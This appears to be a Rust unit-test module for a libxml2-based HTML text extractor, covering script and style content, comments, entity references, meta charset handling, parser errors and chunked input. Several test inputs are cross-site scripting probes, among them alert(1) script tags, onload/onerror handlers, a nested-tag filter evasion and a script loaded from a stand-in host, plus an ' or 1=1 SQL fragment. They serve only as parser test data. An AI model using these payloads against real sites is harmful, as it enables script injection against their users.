            (b"<script>if (a < b && c > d) { x = 1; }</script>", &[b"html=if (a < b && c > d) { x = 1; }"], false),
            (b"<style>p { color: red; } a > b {}</style>", &[b"html=p { color: red; } a > b {}"], false),
            (b"<script>a</script><script>b</script>", &[b"html=a", b"html=b"], false),
            (b"<script><!-- alert(1) --></script>", &[b"html=<!-- alert(1) -->"], false),
            (b"<SCRIPT SRC=http://x/x.js></SCRIPT>", &[b"html=http://x/x.js", b"html="], false),
            (b"\"><script>alert(1)</script>", &[b"html=alert(1)", b"html=\">"], false),
            (b"<script>if (a < b && c > d) { x = \"</p>\"; }</script>", &[b"html=if (a < b && c > d) { x = \"</p>\"; }"], true),
        ]);
    }

    /// Comments, processing instructions and the document type are not reported.
    #[test]
    fn comments_and_instructions() {
        check_in_pieces(&[
            (b"<!-- comment --><p>t</p>", &[b"html=t"], false),
            (b"<p><!-- comment ' or 1=1 -->t</p>", &[b"html=t"], false),
            (b"<p>t<!-- a -- b -->u</p>", &[b"html=tu"], false),
            (b"<?php echo 1; ?><p>t</p>", &[b"html=t"], false),
            (b"<p><?pi x?>t</p>", &[b"html=t"], false),
            (b"<!--> <p>t</p>", &[], true),
            (b"<p>t</p><!-- after -->", &[b"html=t"], false),
        ]);
    }

    /// Text is cut at every reference and each piece is trimmed; a reference that
    /// is not known stays as it is written.
    #[test]
    fn references() {
        check_in_pieces(&[
            (b"<p>&lt;script&gt; &amp; &quot;x&quot; &nbsp; &copy; &eacute;</p>", &[b"html=<script>&\"x\"\xc2\xa0\xc2\xa9\xc3\xa9"], false),
            (b"<p>&#60;&#x3c;&#x41;</p>", &[b"html=<<A"], false),
            (b"<p>&amp;lt;</p>", &[b"html=&lt;"], false),
            (b"<p>a &amp; b</p>", &[b"html=a&b"], false),
            (b"<p>&unknown; x</p>", &[b"html=&unknown; x"], false),
            (b"<p>&Eacute;&eacute;</p>", &[b"html=\xc3\x89\xc3\xa9"], false),
        ]);
    }

    /// A meta element can name the encoding; what follows it is converted. The
    /// first one counts.
    #[test]
    fn meta_names_the_encoding() {
        check_in_pieces(&[
            (b"<meta http-equiv=\"Content-Type\" content=\"text/html; charset=iso-8859-1\"><p>t\xe9</p>", &[b"html=Content-Type", b"html=text/html; charset=iso-8859-1", b"html=", b"html=t\xc3\xa9"], false),
            (b"<meta charset=\"windows-1252\"><p title=\"\x93x\x94\">t\xe9\x80</p>", &[b"html=windows-1252", b"html=", b"html=\xe2\x80\x9cx\xe2\x80\x9d", b"html=t\xc3\xa9\xe2\x82\xac"], false),
            (b"<meta charset=latin1><p>t\xc3\xa9</p>", &[b"html=latin1", b"html=", b"html=t\xc3\x83\xc2\xa9"], false),
            (b"<meta charset=utf-8><meta charset=latin1><p>t\xc3\xa9</p>", &[b"html=utf-8", b"html=", b"html=latin1", b"html=", b"html=t\xc3\xa9"], false),
            (b"<meta http-equiv=content-type content=\"CHARSET= latin1\"><p>t\xe9</p>", &[b"html=content-type", b"html=CHARSET= latin1", b"html=", b"html=t\xc3\xa9"], false),
            (b"<meta charset=\"  ISO_8859-1\"><p>t\xe9</p>", &[b"html=  ISO_8859-1", b"html=", b"html=t\xc3\xa9"], false),
        ]);
    }

    /// A meta element can name the encoding; what follows it is converted. The
    /// first one counts. These come out differently when cut into pieces.
    #[test]
    fn meta_names_the_encoding_whole() {
        check(&[
            (b"<meta charset=\"uf-8\"><p>t</p>", &[b"html=uf-8", b"html=", b"html=t"], true),
            (b"<meta charset=utf-16><p>t</p>", &[b"html=utf-16", b"html=", b"html=t"], true),
        ]);
    }

    /// Whatever libxml2 reports as an error makes the parser fail; what was found
    /// is reported all the same.
    #[test]
    fn errors() {
        check_in_pieces(&[
            (b"</div>abc", &[], true),
            (b"<b><i>x</b></i>", &[b"html=x"], true),
            (b"<div class=\"a\" class=\"b\">t</div>", &[b"html=a", b"html=t"], true),
            (b"<div class=\"unterminated>t</div>", &[b"html=unterminated>t</div>", b"html="], true),
            (b"<div", &[], false),
            (b"<div>t", &[b"html=t"], false),
            (b"<svg onload=alert(1)>", &[b"html=alert(1)", b"html="], true),
            (b"<p>t</p>trailing", &[b"html=t", b"html=trailing"], false),
            (b"<a><a>nested</a></a>", &[b"html=", b"html=nested"], true),
            (b"<p><div>block in p</div></p>", &[b"html=", b"html=block in p"], true),
            (b"<b>bold<p>para</b>", &[b"html=bold", b"html=para"], true),
            (b"<!-- unterminated", &[], true),
            (b"<p title=a\"b>t</p>", &[b"html=a\"b", b"html=t"], false),
            (b"<p>x</p >", &[b"html=x"], false),
            (b"<a data-x=\"1\" aria-label=\"l\" x:y=\"z\" _u=\"1\" 1n=\"2\">t</a>", &[b"html=1", b"html=l", b"html=z", b"html=1", b"html=t"], true),
            (b"<title><b>t</b></title>", &[b"html=t"], false),
            (b"<textarea><b>not bold</b></textarea>", &[b"html=not bold"], false),
            (b"<p>&AMP; &LT;</p>", &[b"html=&AMP;&LT;"], false),
        ]);
    }

    /// Whatever libxml2 reports as an error makes the parser fail; what was found
    /// is reported all the same. These come out differently when cut into pieces.
    #[test]
    fn errors_whole() {
        check(&[
            (b"<unknown>t</unknown>", &[b"html=t"], true),
            (b"<custom-tag attr=\"1\">t</custom-tag>", &[b"html=1", b"html=t"], true),
            (b"<div>t</span></div>", &[b"html=t"], true),
            (b"<p>&undefined; &amp x & y</p>", &[b"html=&undefined;&ampx&y"], true),
            (b"<p>&#xZ;</p>", &[b"html=Z;"], true),
            (b"<p>&#0;</p>", &[b"html="], true),
            (b"<p>&#1114112;</p>", &[b"html="], true),
            (b"<html><html><body><body>t</body></html>", &[b"html=t"], true),
            (b"<svg><script>alert(1)</script></svg>", &[b"html=alert(1)"], true),
            (b"<math><mi>x</mi></math>", &[b"html=x"], true),
            (b"<html>text<body>more</body>after</html>after2", &[b"html=text", b"html=moreafter"], true),
            (b"<script>a</scrip>b</script>", &[b"html=a</scrip>b"], true),
            (b"<p>a</br>b</p>", &[b"html=ab"], true),
            (b"<p =x>t</p>", &[b"html=t"], true),
            (b"<scr<script>ipt>alert(1)</scr</script>ipt>", &[b"html=ipt>alert(1)", b"html=ipt>"], true),
        ]);
    }

    /// A byte that is not UTF-8 is an error, and from there on the input is read as
    /// ISO-8859-1.
    #[test]
    fn bytes_that_are_not_utf8() {
        check_in_pieces(&[
            (b"<a href=\"&qu\xfft;&lt;\">x</a>", &[b"html=&\xc3\xbft;<", b"html=x"], true),
        ]);
    }

    /// A byte that is not UTF-8 is an error, and from there on the input is read as
    /// ISO-8859-1. These come out differently when cut into pieces.
    #[test]
    fn bytes_that_are_not_utf8_whole() {
        check(&[
            (b"<p>bad \xff byte</p>", &[b"html=bad \xc3\xbf byte"], true),
            (b"<a href=\"bad\xff\">caf\xc3\xa9</a>", &[b"html=bad\xc3\x83", b"html=caf\xc3\x83\xc2\xa9"], true),
            (b"<p>nul\x00byte</p>", &[b"html=nul byte"], true),
            (b"<!DOCTYPE htm\xa9><br href=v1>", &[b"html=v1", b"html="], true),
        ]);
    }

    /// Nothing is read of a document of up to four bytes, which is no error.
    #[test]
    fn short_and_empty_input() {
        check_in_pieces(&[
            (b"", &[], false),
            (b" ", &[], false),
            (b"<", &[], false),
            (b"<p>", &[], false),
            (b"abcd", &[], false),
            (b"abcde", &[b"html=abcde"], false),
            (b"<p>&", &[], false),
            (b"<p>t", &[], false),
        ]);
    }

    /// What a document cut at awkward places comes to.
    #[test]
    fn cut_into_pieces() {
        assert_eq!(parse(&[b"<p>he", b"llo wor", b"ld</p>"]), (pairs(&[b"html=hello world"]), false));
        assert_eq!(parse(&[b"<p>a &am", b"p; b</p>"]), (pairs(&[b"html=a&b"]), false));
        assert_eq!(parse(&[b"<a hr", b"ef=\"x\" tit", b"le=y>t<", b"/a>"]), (pairs(&[b"html=x", b"html=y", b"html=t"]), false));
        assert_eq!(parse(&[b"<scr", b"ipt>ale", b"rt(1)</scr", b"ipt>"]), (pairs(&[b"html=alert(1)</scr"]), true));
        assert_eq!(parse(&[b"<p>caf\xc3", b"\xa9</p>"]), (pairs(&[b"html=caf\xc3\xa9"]), false));
        assert_eq!(parse(&[b"<p>t</p", b">"]), (pairs(&[b"html=t"]), false));
        assert_eq!(parse(&[b"<img src=x one", b"rror=alert(1)", b">"]), (pairs(&[b"html=x", b"html=alert(1)", b"html="]), false));
        assert_eq!(parse(&[b"<meta charset=latin1", b"><p>t\xe9</p>"]), (pairs(&[b"html=latin1", b"html=", b"html=t\xc3\xa9"]), false));
        assert_eq!(parse(&[b"<!-- a -", b"-><p>t</p>"]), (pairs(&[b"html=t"]), false));
        assert_eq!(parse(&[b"<a href=\"a>b", b"\">t</a>"]), (pairs(&[b"html=a>b", b"html=t"]), false));
    }
}
